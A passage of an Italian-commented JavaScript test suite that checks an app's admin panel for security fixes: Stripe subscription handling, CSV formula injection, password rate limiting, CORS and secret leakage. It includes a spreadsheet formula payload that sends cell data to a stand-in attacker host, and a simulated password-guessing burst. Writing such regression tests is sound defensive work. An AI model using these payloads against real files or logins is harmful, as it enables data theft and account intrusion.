  // ma su Stripe l'abbonamento resta attivo e non parte nessun rimborso: paga e non ha Pro, finché non arriva un altro avviso.
  it('CHIUSO: Togli un pagamento Stripe dal pannello → sparisce dall’elenco, il piano non cambia', async () => {
    await pro(); const p = riga('SELECT * FROM pagamenti_abb');
    expect(p.fonte).toBe('stripe');
    const r = await (await pannello('togli-pagamento', { id: p.id })).json();
    expect(r).toMatchObject({ cambiata: false });
    expect(utente()).toMatchObject({ piano: 'pro', stripe_abbonamento: 'sub_1' });
    expect(righe('SELECT * FROM pagamenti_abb').length).toBe(0);
  });
  // BUCO (MEDIA): Bloccare, o rimettere "Prova", chi paga con Stripe non ferma gli addebiti. "Prova" dura fino al prossimo avviso, che rimette Pro.
  it('CHIUSO: bloccare o mettere in Prova dal pannello chi paga con Stripe chiude il suo abbonamento', async () => {
    await pro(); const id = utente().id;
    expect((await pannello('utente', { id, stato: 'bloccato' })).status).toBe(200);
    expect(chiusi()).toEqual(['subscriptions/sub_1']);
    expect(utente().stripe_abbonamento).toBeNull();
    const g2 = await pro('due@esempio.it'); chiamate.length = 0;
    await pannello('utente', { id: utente('due@esempio.it').id, piano: 'prova' });
    expect(chiusi().length).toBe(1);
    expect(utente('due@esempio.it')).toMatchObject({ piano: 'prova', stripe_abbonamento: null });
    expect(g2).toBeTruthy();
  });
  // BUCO (BASSA/MEDIA): il file "Scarica CSV" contiene i testi degli utenti così come sono. Un nome attività che comincia con = + - @
  // viene eseguito come FORMULA quando il titolare apre il file con Excel (può mandare fuori i dati del foglio o aprire un link).
  it('CHIUSO: nel CSV un’attività che comincia con "=" non è più una formula', async () => {
    const g = await entra();
    await chiedi('/account/profilo', { attivita: '=HYPERLINK("http://cattivo.esempio/?"&A2;"Clicca")', citta: '@SUM(1+1)', telefono: '+39 333' }, g);
    const csv = await (await pannello('csv')).text();
    expect(csv).toContain('"\'=HYPERLINK(""http://cattivo.esempio/?""&A2;""Clicca"")"');
    expect(csv).toContain('"\'@SUM(1+1)"');
    expect(csv).toContain('"+39 333"');   // un numero di telefono resta com'è
  });
  // BUCO (BASSA): il commento dice "10 password sbagliate in un'ora", ma chi tira a indovinare manda UNA richiesta per password:
  // ne prova 40 l'ora per indirizzo di rete (e cambiando indirizzo ricomincia: non c'è un tetto generale). TENTATIVI_ORA qui non conta.
  it('CHIUSO: da un indirizzo di rete si provano 10 password diverse l’ora; la stessa sbagliata 4 volte conta una', async () => {
    for (let g = 0; g < 9; g++) expect((await Promise.all([0, 1, 2, 3].map(() => chiedi('/pannello/api/admin/utenti', null, 'sempre-la-stessa', { 'CF-Connecting-IP': '203.0.113.9' }, 'GET')))).map(r => r.status)).toEqual([401, 401, 401, 401]);
    expect((await chiedi('/pannello/api/admin/utenti', null, PW, { 'CF-Connecting-IP': '203.0.113.9' }, 'GET')).status).toBe(200);
    const prova = i => chiedi('/pannello/api/admin/utenti', null, 'sbagliata-' + String(i).padStart(7, '0'), { 'CF-Connecting-IP': '203.0.113.7' }, 'GET');
    const stati = (await Promise.all(Array.from({ length: 45 }, (_, i) => prova(i)))).map(r => r.status);
    expect(stati.filter(s => s === 401).length).toBe(10);
    expect(stati.filter(s => s === 429).length).toBe(35);
    expect(riga("SELECT COUNT(*) AS n FROM registro_pannello WHERE strada = 'password sbagliata'").n).toBeGreaterThanOrEqual(10);
    // da un altro indirizzo si ricomincia da capo, e la password giusta passa
    expect((await chiedi('/pannello/api/admin/utenti', null, 'sbagliata-altro-ip', { 'CF-Connecting-IP': '203.0.113.8' }, 'GET')).status).toBe(401);
    expect((await chiedi('/pannello/api/admin/utenti', null, PW, { 'CF-Connecting-IP': '203.0.113.8' }, 'GET')).status).toBe(200);
    // a posto: l'indirizzo fermato resta fermo anche con la password giusta, fino all'ora dopo
    expect((await chiedi('/pannello/api/admin/utenti', null, PW, { 'CF-Connecting-IP': '203.0.113.7' }, 'GET')).status).toBe(429);
  });
  // BUCO (BASSA): le risposte del pannello (email, telefoni, frasi) escono con "Access-Control-Allow-Origin: *". Non c'è un cookie,
  // quindi un sito qualunque non entra senza la password; ma con la password in mano le legge da qualsiasi pagina, non solo dal pannello.
  it('CHIUSO: le risposte del pannello non sono leggibili da un altro sito; l’app continua a parlare col server', async () => {
    await entra();
    const r = await chiedi('/pannello/api/admin/utenti', null, PW, { Origin: 'https://cattivo.esempio' }, 'GET');
    expect(r.status).toBe(200); expect(r.headers.get('Access-Control-Allow-Origin')).toBeNull();
    const pre = await chiedi('/pannello/api/admin/utenti', null, null, { Origin: 'https://cattivo.esempio' }, 'OPTIONS'); expect(pre.headers.get('Access-Control-Allow-Origin')).toBeNull();
    expect((await chiedi('/account/io', null, 'x', { Origin: 'https://dimmelo.app' }, 'GET')).headers.get('Access-Control-Allow-Origin')).toBe('*');
    // e quello che si fa dal pannello resta nel registro
    await pannello('utente', { id: utente().id, stato: 'bloccato' });
    expect(riga("SELECT dettaglio FROM registro_pannello WHERE strada = 'admin/utente'").dettaglio).toContain('stato=bloccato');
    expect((await (await chiedi('/pannello/api/registro', null, PW, {}, 'GET')).json()).righe.length).toBeGreaterThan(0);
  });
  it('a posto: il pannello mostra i numeri della copia online, mai i dati dentro; e mai i gettoni o le impronte', async () => {
    const g = await pro();
    await chiedi('/account/copia', { dati: 'SEGRETO-DEI-CLIENTI', lavori: 3, clienti: 2, cose: 5, dispositivo: 'tel-1' }, g);
    for (const s of ['utenti', 'panoramica', 'analisi', 'csv', 'utente?id=' + utente().id]) {
      const t = await (await pannello(s)).text();
      expect(t, s).not.toContain('SEGRETO-DEI-CLIENTI'); expect(t, s).not.toContain(g);
      expect(t, s).not.toContain(riga('SELECT impronta FROM sessioni').impronta);
      expect(t, s).not.toContain('cus_1'); expect(t, s).not.toContain('sk_test_finta'); expect(t, s).not.toContain(FIRMA);
    }
    const vecchia = await (await chiedi('/pannello/api/dati', null, PW, {}, 'GET')).text();
    expect(vecchia).not.toContain('SEGRETO-DEI-CLIENTI'); expect(vecchia).not.toContain(g);
  });
});

// =====================================================================================================================
describe('4. Segreti', () => {
  it('a posto: quando Stripe risponde errore, né la risposta all’app né la Storia contengono la chiave', async () => {
    const g = await entra(); rotto = true;
    const r = await chiedi('/account/paga', {}, g), t = await r.text();
    expect(r.status).toBe(502); expect(t).not.toContain('sk_test_finta'); expect(t).not.toContain(FIRMA);
    expect(JSON.stringify(righe('SELECT * FROM storia'))).not.toContain('sk_test_finta');
  });
  it('a posto: /account/io e /account/abbonamento non dicono il codice cliente né l’abbonamento Stripe', async () => {
    const g = await pro();
    for (const s of ['io', 'abbonamento']) {
      const t = await (await chiedi('/account/' + s, null, g, {}, 'GET')).text();
      expect(t).not.toContain('cus_1'); expect(t).not.toContain('sub_1');
    }
  });
});
